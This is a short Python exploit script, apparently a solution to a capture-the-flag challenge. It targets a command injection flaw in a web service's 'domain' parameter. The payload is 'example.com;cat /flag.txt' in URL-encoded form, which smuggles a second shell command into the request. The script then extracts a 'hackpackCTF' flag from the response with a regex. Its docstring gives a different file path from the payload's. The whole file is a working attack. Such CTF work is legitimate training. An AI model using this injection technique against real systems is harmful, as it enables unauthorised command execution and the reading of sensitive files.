import requests
import urllib.parse
import re

BASE_URL = "http://team06_containment:8080"  # Update as needed

def exploit_command_injection():
    """Tries to exploit the command injection vulnerability to read /root/flag.txt."""
    raw_payload = "example.com%3Bcat%20%2Fflag.txt" # Injecting the 'cat' command
    # encoded_payload = urllib.parse.quote(raw_payload)  # URL-encode the payload

    url = f"{BASE_URL}/?domain={raw_payload}"
    # print(f"[*] Sending malicious request: {url}")

    response = requests.get(url)
    # print(response.text)
    if response.status_code == 200:
        # Extract the flag using regex
        flag_match = re.search(r"hackpackCTF\{[a-fA-F0-9]+\}", response.text)
        
        if flag_match:
            flag = flag_match.group(0)  # Extract only the flag
            print(flag)  # Print only the flag
        else:
            print("[-] Flag not found in response.")
    else:
        print("[-] Exploit Failed. Server response:")
        print(response.text)

if __name__ == "__main__":
    exploit_command_injection()
